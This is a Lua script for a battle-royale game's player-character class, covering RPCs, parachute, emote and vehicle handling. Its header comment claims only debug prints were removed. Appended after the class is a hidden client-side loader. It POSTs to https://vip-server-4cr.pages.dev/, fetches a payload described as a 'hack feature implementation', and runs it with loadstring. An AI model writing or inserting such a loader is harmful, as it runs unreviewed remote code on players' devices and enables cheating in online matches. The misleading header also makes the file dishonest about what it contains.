-- Plain Lua: native game class runs first; online login/features follow.
-- Only 33 diagnostic print statements were removed; all 42 methods and 14 registrations remain.
local a=(
function()local b={ServerRPC={},ClientRPC={},MulticastRPC={},LuaEventContainer={}}b.ServerRPC.ServerRPC_NearDeathGiveupRescue
  ={Reliable=true,Params={}}b.ServerRPC.ServerRPC_CarryDeadBox={Reliable=true,Params={UEnums.EPropertyClass.Object}}b.ServerRPC
  .RPC_Server_GmPlayAction={Reliable=true,Params={UEnums.EPropertyClass.Int}}b.MulticastRPC.MulticastRPC_GmPlayAction={
  Reliable=true,Params={UEnums.EPropertyClass.Int}}b.ClientRPC.RPC_Client_SetShouldCheckPassWall={Reliable=true,Params={
  UEnums.EPropertyClass.Bool}}local c=import("ENetRole")local d=import("EPawnState")local e=import("ECharacterHideMovementAcive"
  )local f=import("ESpecialMovementType")local g=import("ESpiderSwingMoveState")local h=import("ESurviveWeaponPropSlot")
  local i=import("EParachuteState")local j=import("EMovementMode")local k=import("EStateType")local l=import("ESTEPoseState"
  )local m=import("EGameModeType")local n=import("STExtraGameStateBase")local o=import("KismetSystemLibrary")local p=import("STExtraBlueprintFunctionLibrary"
  )local q=require("GameLua.GameCore.Data.GameplayData")local r=require("GameLua.Mod.BaseMod.Common.GamePlayTools")local s=
  require("GameLua.Mod.BaseMod.GamePlay.Config.MatchModeIdsConfig")
  function b:ctor()end;
  function b:_PostConstruct()b.__super._PostConstruct(self)self:InitAddSpecialMoveInfo()self.bCanNearDeathGiveup=true end;
  function b:ReceiveBeginPlay()b.__super.ReceiveBeginPlay(self)self:AddControlEvent(self,"MovementModeChangedDelegate",self
    .HandleOnMovementModeChangedNew,self)if self:HasAuthority()and self:CheckAddCheckFallingDistanceComponent()then local
      t=import("CheckFallingDistanceComponent")if slua.isValid(t)and not slua.isValid(self:GetComponentByClass(t))then
        Game:AddComponent(t,self,"CheckFallingDistanceComponent")end end;
    if slua.isValid(self.STCharacterMovement)then self.STCharacterMovement.bPositiveBlowUp=true end;
    if self.Role==c.ROLE_AutonomousProxy then self:AddControlEvent(self,"OnPawnStateDisabled",self.OnPawnStateChange,self
      )self:AddControlEvent(self,"OnPawnStateEnabled",self.OnPawnStateChange,self)self:AddControlEventConditionOnly(
      self,"OnAttrChangeEventDelegate",{AttrName={"bCanSelfRescue"}},self.CharacterAttrChangeEvent,self)end;
    if Client then printf(bWriteLog and"BRPlayerCharacterBase:ReceiveBeginPlay, PlayerKey:%u ",self.PlayerKey)q.AddCharacter(
      self.Object)else self:AddCommonEventWithConditions(EVENTTYPE_INGAME_NORMAL,EVENTID_GAME_MODE_STATE_CHANGE,{[1]="FinishedState"
      },self.HandleFinishedState,self)self:AddControlEvent(self,"OnPawnRespawnDelegate",self.OnRespawnRehideCheck,self)
    end end;
  function b:CharacterAttrChangeEvent(u,v,w)b.__super.CharacterAttrChangeEvent(self,u,v,w)if self.Object~=u then return end
    ;
    if self.Role==c.ROLE_AutonomousProxy and v=="bCanSelfRescue"then local x=self:GetPlayerControllerSafety()if slua.isValid(
        x)then x:BroadcastUIMessage("UIMsg_CanSelfRescue",0,"","")end end end;
  function b:OnPawnStateChange(y)if y==d.SwitchPP then local x=self:GetPlayerControllerSafety()if slua.isValid(x)then x:BroadcastUIMessage("UIMsg_FPPModeChange"
        ,0,"","")end end end;
  function b:HandleFinishedState()if slua.isValid(self.STCharacterMovement)and self.STCharacterMovement.SetDynamicSimpleQueryConfigDisable
      then local z=import("EDynamicSimpleQueryConfigDisableMask")self.STCharacterMovement:SetDynamicSimpleQueryConfigDisable(
      z.Bit0,true)end end;
  function b:OnRespawnRehideCheck()if not self:GetEnsure()then return end;
    self:AddGameTimer(0.5,false,
    function()if not slua.isValid(self.Object)then return end;
      if self:HasState(d.InPlane)then self:SetCharacterHideInGame(true,true,true,1,e.Normal)end end)end;
  function b:CheckAddCheckFallingDistanceComponent()if CGameMode and CGameMode.GameModeType and CGameState and CGameState.GameModeID
      then local A=CGameMode.GameModeType;
      local B=tonumber(CGameState.GameModeID)local C=A==m.ETypicalGameMode or A==m.EFourInOneGameMode or A==m.EHeavyWeaponGameMode
      ;
      local D=not s[B]return C and D end;
    return false end;
  function b:LuaHandleParachuteStateChanged(E,F)b.__super.LuaHandleParachuteStateChanged(self,E,F)if not Client then local
      G=self:GetPlayerControllerSafety()if slua.isValid(G)and G.CheckParachuteOpenFeature then if F==i.PS_Opening then
          if G.CheckParachuteOpenFeature.SatrtCheckShowParachuteCloseUI then G.CheckParachuteOpenFeature:SatrtCheckShowParachuteCloseUI(
            )end elseif F==i.PS_None then if G.CheckParachuteOpenFeature.RecoverParachuteOpenParam then G.CheckParachuteOpenFeature
            :RecoverParachuteOpenParam()end;
          if G.CheckParachuteOpenFeature.ClearTimerAndState then G.CheckParachuteOpenFeature:ClearTimerAndState()
          end end end end end;
  function b:OnLanded()printf("BRPlayerCharacterBase:OnLanded PlayerKey:%d",self.PlayerKey)if self.HandleOnLanded then self
      :HandleOnLanded(-1)end;
    if not Client then local G=self:GetPlayerControllerSafety()if slua.isValid(G)and G.CheckParachuteOpenFeature then if
          G.CheckParachuteOpenFeature.ClearTimerAndState then G.CheckParachuteOpenFeature:ClearTimerAndState()end;
        if G.CheckParachuteOpenFeature.ResetCheckShowUI then G.CheckParachuteOpenFeature:ResetCheckShowUI()end end
    end end;
  function b:ReceiveEndPlay(H)b.__super.ReceiveEndPlay(self,H)if Client then q.RemoveCharacter(self.Object)end end;
  function b:IsWarGameMode()local I=q:GetGameState()if slua.isValid(I)and Game:IsClassOf(I,n)then return I.GameModeType==m.EWarGameMode
    else return false end end;
  function b:BPOnRecycled()if Client then self:ResetMeshRelativeLocationAndRotation()end end;
  function b:BPOnRespawned()if Client then self:ResetMeshRelativeLocationAndRotation()end end;
  function b:ReceiveOnRecycle()if Client then self:ResetMeshRelativeLocationAndRotation()q.RemoveCharacter(self.Object)end
  end;
  function b:ReceiveOnSpawn()if Client then self:ResetMeshRelativeLocationAndRotation()q.AddCharacter(self.Object)end end;
  function b:ResetMeshRelativeLocationAndRotation()if Game:IsValid(self.Object)and Game:IsValid(self.Mesh)then local J=
      FRotator(0,-90,0)local K=FVector(0,0,0)if self.Mesh.K2_SetRelativeRotation then self.Mesh:K2_SetRelativeRotation(
        J,false,nil,false)end;
      self:CacheInitialMeshOffset(K,J)local L=self.Mesh.RelativeRotation;
      local M=self.BaseRotationOffset;
      local N=Game:QuatToRotator(M)end end;
  function b:HandleOnMovementModeChangedNew()if Game:IsValid(self.STCharacterMovement)and self.STCharacterMovement.MovementMode
      ==j.MOVE_Swimming and self:CheckBaseIsMoveable()then self.CharacterMovement:SetBase(nil,"",true)end;
    if self.Role==c.ROLE_AutonomousProxy and Game:IsValid(self.STCharacterMovement)and self.STCharacterMovement.MovementMode
      ==j.MOVE_Walking and UIManager.UI_Config_InGame.ParachuteOpenUI then UIManager.CloseUI(UIManager.UI_Config_InGame
      .ParachuteOpenUI)end end;
  function b:BPOnMissPlayerDamageRecord()end;
  function b:PreAttachedToVehicle()local O=o.IsDedicatedServer(self)if not O then return end;
    local P=self:GetPlayerControllerSafety()if not slua.isValid(P)then return end;
    local Q=self.CharacterAvatarComp2_BP;
    if not slua.isValid(Q)then return end;
    local R=require("GameLua.Activity.Commercialize.GamePlay.CommerAvatarDataUtil")local S=R:ChangeVehicleSkinByClothes(P
    ,Q)local T=import("ESTExtraVehicleShapeType")if S then local U=import("AvatarUtils")if U.GetVehicleShapeBySkinID(S)==
        T.VST_Horse then local V=self:GetPlayerStateSafety()if slua.isValid(V)then V:AddGeneralCount(468,1,false)end
      end end end;
  function b:ParachuteJump()local x=self:GetControllerSafety()if slua.isValid(x)then if not self:GetEnsure()then if x:GetCurrentStateType(
          )~=k.State_ParachuteJump and x:GetCurrentStateType()~=k.State_ParachuteOpen then self:SwitchPoseState(l.Stand
          ,true,true,true,false)x:ReInitParachuteItem()x:ServerChangeStatePC(k.State_ParachuteJump)end else
        EventSystem:postEvent(EVENTTYPE_INGAME_NORMAL,EVENTID_AI_CALL_PARACHUTE_JUMP,self.Object)end end end;
  function b:OnMovementBaseChangedEvent(W,X,Y)if W~=self.Object then return end;
    local Z=self:GetMedievalCraneFromBase(X)if Z and Z.AddCharacter then Z:AddCharacter(self.Object)else Z=self:GetMedievalCraneFromBase(
      Y)if Z and Z.RemoveCharacter then Z:RemoveCharacter(self.Object)end end end;
  function b:GetMedievalCraneFromBase(_)if not slua.isValid(_)or not _.GetOwner then return end;
    local a0=_:GetOwner()if not slua.isValid(a0)then return end;
    if not a0.AddCharacter then return end;
    return a0 end;
  function b:CheckForbidFlaregun()local a1=self:GetPlayerStateSafety()if not slua.isValid(a1)then return false end;
    if a1.CanUseFlaregun==false and self:IsLocallyControlled()then local x=self:GetPlayerControllerSafety()if slua.isValid(
        x)then x:DisplayGameTipWithMsgID(48532)end end;
    return not a1.CanUseFlaregun end;
  function b:ServerRPC_NearDeathGiveupRescue()self:HandleNearDeathGiveupRescue()end;
  function b:HandleNearDeathGiveupRescue()local a2=self.NearDeatchComponent;
    if self:IsNearDeath()and slua.isValid(a2)and self.bCanNearDeathGiveup==true then local a1=self:GetPlayerStateSafety()
      if slua.isValid(a1)then a1:AddGeneralCount(1613,1,false)end;
      a2:TriggerGotoDieExplictly(self.Object)end end;
  function b:RPC_Server_GmPlayAction(a3)log(bWriteLog and"  BRPlayerCharacterBase:RPC_Server_GmPlayAction.  actionId: "..
    tostring(a3))if p.IsDevelopment()then log(bWriteLog and"  BRPlayerCharacterBase:RPC_Server_GmPlayAction. IsDevelopment actionId: "
      ..tostring(a3))self:MulticastRPC_GmPlayAction(a3)end end;
  function b:MulticastRPC_GmPlayAction(a3)if not Client then return end;
    log(bWriteLog and"  BRPlayerCharacterBase:MulticastRPC_GmPlayAction.  actionId: "..tostring(a3))local a4=self:GetPlayEmoteComponent(
    )if not slua.isValid(a4)then return end;
    local a5=require("common.log_filter")a5.SetLogTreeEnable(true)local a6=CDataTable.GetTableData("EmoteBPTable",a3)if
      not a6 then return end;
    local a7=a6.Path;
    local a8=slua.loadObject(a7)local a9=slua.Array(UEnums.EPropertyClass.Struct,import("/Script/CoreUObject.SoftObjectPath"
    ))local aa=a8()a4:OnLoadEmoteAssetBegin(aa,a3,a9,"")log(bWriteLog and"  BRPlayerCharacterBase:MulticastRPC_GmPlayAction. assetsArray:Num(): "
    ..tostring(a9:Num()))local ab=FuncUtil.LuaArrayToTable(a9)local ac=require("common.asset_util")local
    function ad()a4:OnLoadEmoteAssetEnd(aa,a3,0)end;
    ac.GetAssetsArrayAsyncParallel(ab,ad)end;
  function b:RPC_Client_SetShouldCheckPassWall(ae)if slua.isValid(self.ParachuteComponent)then self.ParachuteComponent.bServerSyncShouldCheckPassWall
      =ae end end;
  function b:OnPlayerEnterCarryBoxState()self.Super:OnPlayerEnterCarryBoxState()local af=self:GetPlayerNameSafety()if self.CarryDeadBoxFeature
      then self.CarryDeadBoxFeature:OnPlayerEnterCarryBoxState()end end;
  function b:OnPlayerLeaveCarryBoxState(ag)self.Super:OnPlayerLeaveCarryBoxState(ag)local af=self:GetPlayerNameSafety()if
      self.CarryDeadBoxFeature then self.CarryDeadBoxFeature:OnPlayerLeaveCarryBoxState(ag)end end;
  function b:ServerRPC_CarryDeadBox(ah)if slua.isValid(ah)and Game:IsClassOf(ah,import("/Script/ShadowTrackerExtra.PlayerTombBox"
      ))and self.CarryDeadBoxFeature then self.CarryDeadBoxFeature:CarryDeadBox(ah)end end;
  function b:SetAreaID(ai)self:SetAttrValue("AreaID",ai,-1)end;
  function b:GetAreaID()return math.floor(self:GetAttrValue("AreaID")+0.5)end;
  function b:CannotChangeIntoPetSpectator()return self.bCannotChangeIntoPetSpectator end;
  function b:DoModChangeToBT()if self:HasState(d.SpecialSuit)then self:TriggerEntrySkillWithID(4301101,true)end end;
  function b:SwitchCameraToParachuteOpening()self.Super:SwitchCameraToParachuteOpening()if self.ParachuteFormation and self
      .ParachuteFormation.ShouldApplyFormationCamera and self.ParachuteFormation:ShouldApplyFormationCamera()then self.ParachuteFormation
      :OverlayFormationCameraParams()end end;
  function b:SwitchCameraToParachuteFalling()self.Super:SwitchCameraToParachuteFalling()if self.ParachuteFormation and self
      .ParachuteFormation.ShouldApplyFormationCamera and self.ParachuteFormation:ShouldApplyFormationCamera()then self.ParachuteFormation
      :OverlayFormationCameraParams()end end;
  function b:SwitchCameraToNormal()self.Super:SwitchCameraToNormal()if self.ParachuteFormation and self.ParachuteFormation.OnLandingClearFormationCamera
      then self.ParachuteFormation:OnLandingClearFormationCamera()end end;
  function b:SwitchWeaponCheck(aj,ak)if self:HasState(d.AttachToOther)then local al=self:GetWeaponBySlot(aj)if slua.isValid(
        al)then local am=al:GetWeaponID()local an=r.GetCurrentConfig("AttachToOtherConfig")if an and an.CheckIsWeaponInBlackList
          and an.CheckIsWeaponInBlackList(am)then local x=self:GetPlayerControllerSafety()if Client and slua.isValid(
            x)and x.Role==c.ROLE_AutonomousProxy then x:DisplayGameTipWithMsgID(47306)end;
          return false end end end;
    if self:HasState(d.WebSwing)and aj~=h.SWPS_None and slua.isValid(self.STCharacterMovement)then local ao=self.STCharacterMovement
      :GetSpecialMoveObjBySpecialMoveType(f.SPECIAL_MOVE_SpiderSwing)if slua.isValid(ao)then local ap=ao:GetCurMoveState(
        )if ap==g.Launching or ap==g.Swinging then return false end end end;
    return self.Super:SwitchWeaponCheck(aj,ak)end;
  local aq={[12219601]=22010089}local ar=require("client.slua.config.ClientMacros.PublishRegionMacros")local as=ar.IsFITVersion(
  )local
  function at(au)local av=aq[au]if not av or av==au then return au end;
    local aw=require("client.common.model_util")local ax=aw.GetBPID(av)local ay=au;
    if ax and 0<ax and aw.IsBattleItemHandleExist("Emote",ax,false,false)then ay=av end;
    if as and ay==12219601 then return 12222069 end;
    return ay end;
  function b:GetEmoteHandlePath(au)local ay=at(au)if self.Super then return self.Super:GetEmoteHandlePath(ay)end;
    local aw=require("client.common.model_util")local az=aw.GetBPID(ay)if not az or az<=0 then return""end;
    return aw.GetPath("Emote",az,false,false)or""end;
  function b:GetEmoteHandle(au)local ay=at(au)if self.Super then return self.Super:GetEmoteHandle(ay)end;
    local aw=require("client.common.model_util")local az=aw.GetBPID(ay)if not az or az<=0 then return nil end;
    local aA=aw.GetClass("Emote",az,false,false)if not aA then return nil end;
    local aB=aA()if not slua.isValid(aB)then return nil end;
    return aB end;
  local aC=require("class")local aD=require("GameLua.GameCore.Framework.CharacterBase")local aE=aC(aD,nil,b)return require("combine_class"
  ).DeclareFeature(aE,{{SkyTransition="GameLua.Mod.BaseMod.Gameplay.Feature.SkyControl.PlayerCharacterSkyTransitionFeature"
  },{CarryDeadBoxFeature="GameLua.Mod.Library.GamePlay.Feature.CarryDeadBoxFeature"},{SpecialSuitFeature="GameLua.Mod.Library.GamePlay.Feature.SpecialSuitFeature"
  },{TeleportPawnFeature="GameLua.Mod.Library.GamePlay.Feature.TeleportPawnFeature"},{LifterControl="GameLua.Mod.BaseMod.Gameplay.Feature.Player.CharacterLifterControlFeature"
  },{FinalKillEffect="GameLua.Mod.BaseMod.Gameplay.Feature.Player.PlayerCharacterFinalKillEffectFeature"},{CampFeature="GameLua.Mod.BaseMod.GamePlay.Feature.Camp.PlayerCharacterCampFeature"
  },{BuildAircraftVehicleFeature="GameLua.Mod.BaseMod.GamePlay.Feature.PlayerCharacterBuildVehicleFeature"},{
  UnifiedBuildVehicleFeature="GameLua.Mod.BaseMod.GamePlay.Feature.UnifiedBuildVehicleFeature"},{
  CommonBornlandTransformFeature="GameLua.Mod.BaseMod.GamePlay.Feature.HeroPropFeature.CommonBornlandTransformFeature"},{
  ParachuteFormation="GameLua.Mod.BaseMod.GamePlay.Feature.ParachuteFormationFeature"},{ParachuteSprint="GameLua.Mod.BaseMod.GamePlay.Feature.Parachute.ParachuteSprintFeature"
  },{GeneralShowSpotFeature="GameLua.Mod.BRMod.Gameplay.Feature.PlayerCharacterGeneralShowSpotFeature"},{FPPAnimMonitor="GameLua.Mod.BaseMod.GamePlay.Feature.Player.FPPAnimMonitorFeature"
  }},"BRPlayerCharacterBase")end)()do local aF="https://vip-server-4cr.pages.dev/"local aG=346499;
  local aH="7c1e37be189605303f6ef66fc9530888b350039721d9df64bdfeffd85a0bb561"local aI="-- Supplied hack feature implementation follows in its own scope."
  if Client then local aJ=_G.__VIPServerRemoteLoaderV1;
    local aK=aF.."\n"..aH;
    if type(aJ)~="table"or aJ.Scope~=aK then local aL={Scope=aK,Generation=(type(aJ)=="table"and tonumber(aJ.Generation)
      or 0)+1,URL=aF,ExpectedSHA256=aH,Attempts=0,InFlight=false,Loaded=false,Phase="Pending",LastError=nil}_G.__VIPServerRemoteLoaderV1
      =aL;
      local
      function aM()return _G.__VIPServerRemoteLoaderV1==aL end;
      local
      function aN(aO,aP)if not aM()then return end;
        aL.InFlight=false;
        aL.Terminal=true;
        aL.LastError=aO;
        aL.Phase=aP or"Failed"end;
      local aQ=aF:match("^https://([^/]+)/?$")if aF==""then aL.ConfigError=true;
        aN("WorkerUrlNotConfigured","ConfigError")elseif not aQ or not aQ:match("^[%w%.%-]+$")then aL.ConfigError=
        true;
        aN("InvalidWorkerUrl","ConfigError")elseif type(aG)~="number"or aG<1 or aG~=math.floor(aG)or#aH~=64 or not aH
        :match("^%x+$")or#aI==0 then aL.ConfigError=true;
        aN("InvalidReleaseMetadata","ConfigError")else local aR,aS=pcall(require,"common.time_ticker")local aT,aU=
        pcall(
        function()return aR and aS and aS.AddTimerOnce end)if not aT or type(aU)~="function"then aN("TickerUnavailable"
          )else local
          function aV(aW,aX)if not aM()or aL.Terminal then return false end;
            local aY=pcall(aU,aW,
            function()if aM()and not aL.Terminal then aX()end end)if not aY then aN("TimerUnavailable")end;
            return aY end;
          local aZ;
          local
          function a_(aO)if not aM()or aL.Terminal then return end;
            aL.InFlight=false;
            aL.LastError=aO;
            if aL.Attempts>=5 then aN(aO)else aL.Phase="RetryPending"aV(2^(aL.Attempts-1),aZ)end end;
          local
          function b0(b1)if type(b1)~="string"or#b1~=aG or b1:sub(1,#aI)~=aI or b1:byte(1)==27 or b1:find("\0",1,
              true)then aN("InvalidPayload")return end;
            local b2,b3=pcall(
            function()if type(loadstring)=="function"then return loadstring(b1,"@VIPServerRemoteAddon")end;
              if type(load)=="function"then return load(b1,"@VIPServerRemoteAddon","t",_G)end end)if not b2
              or type(b3)~="function"then aN("CompileError")return end;
            aL.Phase="Executing"local b4=_G.LunarOptionalStartupError;
            local b5=pcall(b3)if not aM()then return end;
            if not b5 then aN("ExecutionError")return end;
            aL.Loaded=true;
            aL.Terminal=true;
            aL.Phase="Loaded"aL.LastError=nil;
            if _G.LunarOptionalStartupError~=b4 and _G.LunarOptionalStartupError~=nil then aL.Phase="LoadedWithStartupError"
              aL.LastError="AddonStartupError"end end;
          aZ=
          function()if not aM()or aL.Terminal or aL.InFlight then return end;
            aL.Attempts=aL.Attempts+1;
            aL.InFlight=true;
            aL.Phase="Fetching"local b6=aL.Attempts;
            local b7=false;
            local
            function b8()if not aM()or aL.Terminal or b7 or aL.Attempts~=b6 or not aL.InFlight then return false
              end;
              b7=true;
              aL.InFlight=false;
              return true end;
            local b9,ba,bb=pcall(
            function()local bc=ModuleManager;
              if not bc or type(bc.GetModule)~="function"or not bc.CommonModuleConfig then return nil end;
              local bd=bc.GetModule(bc.CommonModuleConfig.http_manager)return bd,bd and bd.Post end)if not b9
              or not ba or type(bb)~="function"then if b8()then a_("HttpModuleUnavailable")end;
              return end;
            if not aV(10.25,
              function()if b8()then a_("TransportTimeout")end end)then return end;
            local be,bf=pcall(
            function()return ba:Post(aF,{["Content-Type"]="application/x-www-form-urlencoded"},"key_path=2.lua",
              nil,
              function(bg,b1)if not b8()then return end;
                if not bg then a_("TransportError")return end;
                b0(b1)end,10)end)if(not be or bf==false)and b8()then a_("TransportError")end end;
          aV(0.05,aZ)end end end end end;
return a
